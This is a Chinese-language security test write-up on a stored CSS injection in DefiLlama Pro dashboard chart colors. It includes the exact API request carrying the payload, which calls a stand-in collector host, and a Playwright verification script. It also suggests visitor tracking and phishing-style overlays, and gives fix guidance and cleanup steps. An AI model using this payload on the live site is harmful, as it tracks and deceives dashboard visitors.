# DefiLlama Pro dashboard llamaai-chart tooltip 颜色值 → 存储型 CSS 注入

## 1. 原理

Pro dashboard 的 `llamaai-chart` 卡片，图表配置随 dashboard 持久化：

- 写侧：`POST /api/private/pro-dashboard/save?id=<id>` 把 `items[].inlineChartConfig.series[].styling.color` 原样落库，
  **没有字符白名单**，返回体也原样回显。
- 渲染侧：dashboard 公开（`visibility=public`）后，前端用 ECharts 画图；tooltip 的 legend marker 由字符串拼成
  （chunk `1p9-3foyo6bf_.js`）：

```
<span style="display:inline-block;margin-right:4px;border-radius:10px;
             width:10px;height:10px;background-color:${encodeHTML(color)};"></span>
```

`encodeHTML` 只替换 `& < > " '`，**`;` `(` `)` `:` `/` 全部原样通过**。
因此 `color = "red;background:url(https://collector/x)"` 会在 `;` 处提前闭合
`background-color` 声明，把 `background:url(...)` 变成一条独立且被浏览器采纳的 CSS 声明。

触发条件：受害者（匿名即可）打开 `/pro/{slug}` 并把鼠标悬停到图表上，tooltip 需要 hover 才生成。

能力边界：**纯 CSS**。不执行 JS，读不到 localStorage/cookie，不能直接偷会话；
`url(javascript:...)` 不触发脚本。价值在于 CSS 外带（url() 请求 = 访问者 IP/UA 到采集器）、
界面伪装（`position:fixed;inset:0` 覆盖层）、按条件隐藏/替换 UI。

## 2. 前置条件

1. 任意免费账号的会话 Bearer（`Authorization: Bearer <token>`，来自 features.llama.fi 登录），免费档可建 1 张 public dashboard。
2. 一个已存在的 dashboard id（先建再 `save?id=<id>`）；`visibility` 设为 `public`。
3. 一个 **https** 采集器域名（自签也行，浏览器侧放行即可）。**不要**用 `http://<IP>`——
   Chrome 会按 mixed content 直接阻断（console: `This request was not upgraded to HTTPS
   because its URL's host is an IP address`），看起来像"注入没生效"，其实是请求没发出去。
4. 浏览器侧测试必须真实渲染 + 真实鼠标移动（有头 Chromium / xvfb）。

## 3. 写侧请求（判据：200 且返回体含注入的 color 原文）

```
POST /api/private/pro-dashboard/save?id=<DASHBOARD_ID> HTTP/2
Host: defillama.com
Authorization: Bearer <FREE_SESSION>
Content-Type: application/json

{"data":{"items":[{
  "id":"llamaai-chart--zqx9-cart",
  "kind":"llamaai-chart",
  "colSpan":2,
  "inlineChartConfig":{
    "type":"cartesian","title":"zqx9 cart","description":"zqx9 css probe","valueSymbol":"$",
    "axes":{"x":{"type":"category","field":"x","label":"X"},
            "yAxes":[{"id":"y0","valueSymbol":"$","label":"Y","min":0}]},
    "series":[{
      "name":"Alpha","type":"line",
      "dataMapping":{"xField":"x","yField":"y"},
      "styling":{"color":"red;background:url(https://collector.example/zqx9)"}
    }]
  },
  "inlineChartData":[{"x":"A","y":3},{"x":"B","y":5}]
}],
"dashboardName":"zqx9 echarts tooltip css probe",
"timePeriod":"30d","customTimePeriod":null},
"visibility":"public",
"tags":["zqx9echartscss"],
"description":"zqx9 echarts tooltip color css probe"}
```

注意 `inlineChartData` 必须有数据、`series[].dataMapping` 必须指向存在的字段，否则图表画不出来就没有 tooltip，也就测不到。

## 4. 匿名渲染与判定（两条同时满足才算成立）

Playwright（有头 Chromium + `--no-proxy-server`），无 Cookie / 无 Authorization：

```python
page.goto("https://defillama.com/pro/<SLUG>")
page.wait_for_timeout(6000)               # 等 hydration + ECharts 初始化
box = page.locator("canvas").first.bounding_box()
page.mouse.move(box["x"] + box["width"]/2, box["y"] + box["height"]/2)
page.wait_for_timeout(1500)               # 等 tooltip 生成
html = page.evaluate("""() => {
  const s = [...document.querySelectorAll('span')]
      .find(e => (e.getAttribute('style')||'').includes('background-color'));
  return s ? {outer: s.outerHTML,
              bg: getComputedStyle(s).backgroundImage} : null;
}""")
```

判据：

- a) `outer` 里出现 `background-color:red;background:url(https://collector.example/zqx9);`
- b) `bg === 'url("https://collector.example/zqx9")'`（浏览器真的把注入声明解析成有效 CSS）

只拿到 a) 不够：那只能说明 DOM 里字符串存在。

## 5. 脚本维度阴性（必做，用于定能力边界）

同一张图把 color 换成 `red;background:url(javascript:alert(1))` 重新保存，再触发 tooltip：

- `window.__zqx9` 仍为 0（可在 tooltip 生成后 evaluate 检查）
- `page.on("dialog")` 全程无回调
- tooltip 内无 `onclick/onerror` 等事件属性（且 encodeHTML 会转义 `"'`，本就走不通）

→ 结论：这是 CSS 注入，不是 XSS。报告时不要把"偷会话"当结论（该目标 Pro dashboard 这条链读不到 localStorage）。

## 6. 可做的影响面（纯 CSS 内）

- 外带：`url(https://collector/<标记>)` 会在访客 hover 时发出请求 → 记录谁在什么时候看了这张 dashboard（IP/UA/Referer）。
- 覆盖层：`red;position:fixed;inset:0;background:rgba(255,0,0,.1);z-index:2147483647`，
  tooltip span 本身 10×10，但 `position:fixed;inset:0` 可把它拉满视口 → 界面伪装 / 钓鱼式引导。
- 条件化 UI 变形：`red;opacity:0`、`red;display:none` 等对 tooltip 局部的影响。
- **做不到**：读页面文本做二次外带（CSS 无法读取兄弟节点文本并拼进 URL）；执行 JS；读 cookie/localStorage。

## 7. 与 kb#43597 的区别（别混为一条）

| | kb#43597 | 本条 |
|---|---|---|
| sink | text 卡片 HTML → rehype-sanitize 的 style 正则 | ECharts tooltip marker span 的 `background-color:${color}` |
| 绕过手法 | CSS 注释拆开 `position:fixed` / `z-index:N` 关键字 | 无需绕过过滤器，直接靠 `;` 闭合声明 |
| 载荷载体 | 卡片 `content` 的 style 属性 | `series[].styling.color` |
| 修复点 | 修正 style 过滤器（先规范解析再判危险声明） | 对颜色值做白名单（`#[0-9a-f]{3,8}` / 命名色）或 CSS.escape |

两者写侧同一接口，但 sink 与修复点不同，一条修了不代表另一条修了。同目标上应各测一次。

## 8. 失败时的常见原因

1. **tooltip 没出来**：`inlineChartData` 为空、`dataMapping` 字段名不对、图形在视口外未滚动到、或 headless 用 `dispatchEvent` 假触发。
   用 `page.mouse.move` 真移动，并 `wait_for_timeout` 后再取 DOM。
2. **拿到了挑战页**：headless 直连被 Cloudflare 拦，`/pro/{slug}` 返回的是 challenge；
   用 xvfb + 有头 Chromium 且 `--no-proxy-server` 直连，或先在同源页面内导航。
3. **采集器请求没到**：用了 `http://` + IP（mixed content 被阻断）；或采集器证书拦截了请求。
4. **save 200 但页面上没变化**：dashboard 不是 public、`id` 指向了别的 dashboard，
   或前端缓存了旧配置（换 slug/新开无痕页再试）。
5. **encodeHTML 被硬化**：若后续版本把 `;():/` 也纳入转义，本条失效；
   先静态 grep chunk 中 `encodeHTML` 的替换表与 `background-color:` 拼接点确认。
6. **图形类型不对**：只有 `llamaai-chart` 的 `series[].styling.color` 走这条路径，
   普通 `chart` 卡片可能不读该字段。

## 9. 清理

```
POST /api/private/pro-dashboard/delete?id=<DASHBOARD_ID>
Authorization: Bearer <FREE_SESSION>
```

→ 200；匿名复核 `/pro/<SLUG>` 应 404。